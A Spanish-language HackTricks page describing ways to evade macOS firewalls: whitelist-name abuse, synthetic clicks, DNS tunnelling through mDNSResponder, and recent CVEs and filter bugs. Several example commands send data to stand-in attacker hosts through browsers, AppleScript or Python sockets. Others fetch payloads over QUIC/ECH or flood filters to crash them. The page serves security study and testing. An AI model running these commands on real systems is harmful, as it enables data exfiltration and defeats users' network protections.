# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Cómo eludir los firewalls en macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Técnicas comprobadas

Se comprobó que las siguientes técnicas funcionan con algunas aplicaciones de firewall para macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Abusar de nombres de listas de permitidos

- Por ejemplo, llamar al malware con nombres de procesos de macOS conocidos, como **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Clic simulado

- Si el firewall pide permiso al usuario, hacer que el malware **haga clic en «Permitir»**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Usar binarios firmados por Apple**

- Como **`curl`**, pero también otros como **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Dominios de Apple conocidos

El firewall podría permitir conexiones a dominios conocidos de Apple, como **`apple.com`** o **`icloud.com`**. iCloud podría usarse como C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Elusión genérica

Algunas ideas para intentar eludir firewalls

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Comprobar el tráfico permitido

Conocer el tráfico permitido te ayudará a identificar dominios que podrían estar en listas de permitidos o qué aplicaciones pueden acceder a ellos

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Abusar del DNS

En macOS, un proceso **no** se comunica directamente con el servidor DNS. La resolución de nombres se gestiona mediante **XPC** por **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), un daemon del sistema firmado por Apple; por eso, cada consulta realizada en el equipo sale del host como tráfico **de `mDNSResponder`** , en lugar de hacerlo desde el proceso que la solicitó. Por tanto, los firewalls suelen confiar incondicionalmente en ese daemon: bloquearlo interrumpiría la resolución de nombres en todo el sistema.<sup>[[1]](#references)</sup>

Así, el DNS se convierte en un canal que permanece abierto incluso cuando el firewall bloquea las conexiones de red propias del malware:<sup>[[1]](#references)</sup>

1. El malware intenta conectarse a `evil.com`. El firewall inspecciona su conexión saliente **propia** y la **bloquea**.
2. En su lugar, el malware pide a `mDNSResponder` que **resuelva** `evil.com` mediante XPC.
3. El firewall inspecciona la consulta resultante, ve que el origen es el resolvedor de confianza firmado por Apple y **la permite**.
4. La consulta llega al servidor DNS y, si el atacante opera el servidor autoritativo de `evil.com`, controla ambos extremos del intercambio.

Como el atacante controla esa zona, nunca se necesita una «conexión»: los datos se exfiltran dentro de las **etiquetas consultadas** (p. ej., `<encoded-chunk>.evil.com`) y los comandos vuelven dentro de los **registros de respuesta** (TXT, A, CNAME…), lo que constituye un caso clásico de tunelización DNS que se ejecuta mediante un proceso totalmente incluido en la lista blanca.

Cualquier proceso sin privilegios puede controlar el daemon directamente, lo que permite confirmar fácilmente que la vía está abierta:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Mediante aplicaciones de navegador

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Mediante inyección en procesos

Si puedes **inyectar código en un proceso** al que se le permite conectarse a cualquier servidor, podrías eludir las protecciones del firewall:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Vulnerabilidades recientes para eludir el firewall de macOS (2023-2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Elusión del filtro de contenido web (Tiempo en pantalla): **CVE-2024-44206**
En julio de 2024, Apple corrigió un error crítico en Safari/WebKit que inutilizaba el «Filtro de contenido web» de todo el sistema, utilizado por los controles parentales de Tiempo en pantalla.
Un URI especialmente manipulado (por ejemplo, con «://» codificado dos veces en la URL) no es reconocido por la ACL de Tiempo en pantalla, pero WebKit lo acepta, por lo que la solicitud se envía sin filtrar. Por lo tanto, cualquier proceso que pueda abrir una URL (incluido el código en un entorno aislado o sin firmar) puede acceder a dominios bloqueados explícitamente por el usuario o por un perfil de MDM.<sup>[[2]](#references)</sup>

Prueba práctica (sistema sin parche):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Error en el orden de las reglas de Packet Filter (PF) en las primeras versiones de macOS 14 «Sonoma»
Durante el ciclo beta de macOS 14, Apple introdujo una regresión en el contenedor de espacio de usuario de **`pfctl`**.
Las reglas añadidas con la palabra clave `quick` (utilizada por muchos interruptores de corte de VPN) se ignoraban silenciosamente, lo que provocaba fugas de tráfico incluso cuando la interfaz gráfica de la VPN o del firewall indicaba *bloqueado*. Varios proveedores de VPN confirmaron el error y este se corrigió en la RC 2 (compilación 23A344).<sup>[[6]](#references)</sup>

Comprobación rápida de fugas:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Abuso de los servicios auxiliares firmados por Apple (heredado: anterior a macOS 11.2)
Antes de macOS 11.2, la **`ContentFilterExclusionList`** permitía que unos 50 binarios de Apple, como **`nsurlsessiond`** y el App Store, eludieran todos los firewalls de filtro de sockets implementados con el framework Network Extension (LuLu, Little Snitch, etc.).
El malware podía simplemente iniciar un proceso excluido —o inyectar código en él— y tunelizar su propio tráfico a través del socket ya permitido. Apple eliminó por completo la lista de exclusión en macOS 11.2, pero la técnica sigue siendo relevante en los sistemas que no se pueden actualizar.<sup>[[3]](#references)</sup>

Ejemplo de prueba de concepto (anterior a 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH para evadir los filtros de dominio de Network Extension (macOS 12+)
Los proveedores NEFilter Packet/Data se basan en el SNI/ALPN del TLS ClientHello. Con **HTTP/3 sobre QUIC (UDP/443)** y **Encrypted Client Hello (ECH)** , el SNI permanece cifrado, NetExt no puede analizar el flujo y las reglas de nombre de host suelen fallar en modo abierto, lo que permite que el malware llegue a dominios bloqueados sin tocar el DNS.<sup>[[5]](#references)</sup>

PoC mínimo:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Si QUIC/ECH sigue habilitado, esta es una vía sencilla para evadir los filtros de nombres de host.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Inestabilidad de Network Extension en macOS 15 «Sequoia» (2024–2025)
Las primeras compilaciones 15.0/15.1 bloquean filtros de **Network Extension** de terceros (LuLu, Little Snitch, Defender, SentinelOne, etc.). Cuando se reinicia el filtro, macOS descarta sus reglas de flujo y muchos productos fallan en modo abierto. Inundar el filtro con miles de flujos UDP breves (o forzar QUIC/ECH) puede provocar el bloqueo repetidamente y dejar una ventana para C2/exfiltración, mientras la interfaz gráfica sigue indicando que el firewall está activo.<sup>[[4]](#references)</sup>

Reproducción rápida (entorno de laboratorio seguro):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Consejos sobre herramientas para macOS moderno

1. Inspecciona las reglas PF actuales que generan los firewalls con interfaz gráfica:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Enumera los binarios que ya tienen el entitlement *outgoing-network* (útil para aprovecharlos):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Registra mediante programación tu propio filtro de contenido de Network Extension en Objective-C/Swift.  
   Hay una PoC mínima sin privilegios de root que reenvía paquetes a un socket local en el código fuente de **LuLu** de Patrick Wardle.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: Crear y vulnerar los firewalls de macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [La elusión del filtro de contenido web de Apple permite acceso sin restricciones a contenido bloqueado (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple elimina una función de macOS que permitía a las aplicaciones eludir la seguridad del firewall - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Los productos de ciberseguridad dejan de funcionar tras la actualización a macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Usar la protección de red para ayudar a evitar conexiones de macOS a sitios maliciosos - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Error del firewall de macOS 14 Sonoma corregido! - Blog de Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
